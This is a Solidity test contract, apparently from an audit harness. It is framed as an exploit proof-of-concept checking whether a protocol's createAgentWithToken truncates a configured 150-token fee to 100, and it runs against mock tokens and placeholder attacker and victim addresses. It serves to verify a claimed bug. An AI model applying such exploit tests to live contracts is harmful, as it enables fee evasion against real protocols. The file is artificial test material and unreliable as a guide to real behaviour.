// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9118_L10_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC4);
        _attacker(attacker);
        _victim(FEE_WALLET);
        _protocol(address(blueprint));

        // Owner configures payment token and cost = 150
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 150);

        // Fund attacker and approve protocol
        mockToken.mint(attacker, 1000);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // 1) Direct payWithERC20 transfers exact 150
        uint256 beforeDirect = mockToken.balanceOf(FEE_WALLET);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 150, attacker, FEE_WALLET);
        uint256 directDelta = mockToken.balanceOf(FEE_WALLET) - beforeDirect;
        assertEq(directDelta, 150, "direct payWithERC20 should transfer exact 150");

        // 2) createAgentWithToken at configured cost 150
        bytes32 pid = keccak256("project-l10");
        uint256 beforeCreate = mockToken.balanceOf(FEE_WALLET);
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "serverURL", address(mockToken));
        uint256 createDelta = mockToken.balanceOf(FEE_WALLET) - beforeCreate;

        // Claimed bug: truncation to 100. Assert harmful outcome so test fails if no bug.
        assertEq(createDelta, 100, "vulnerability: createAgent truncates cost to 100");
    }
}
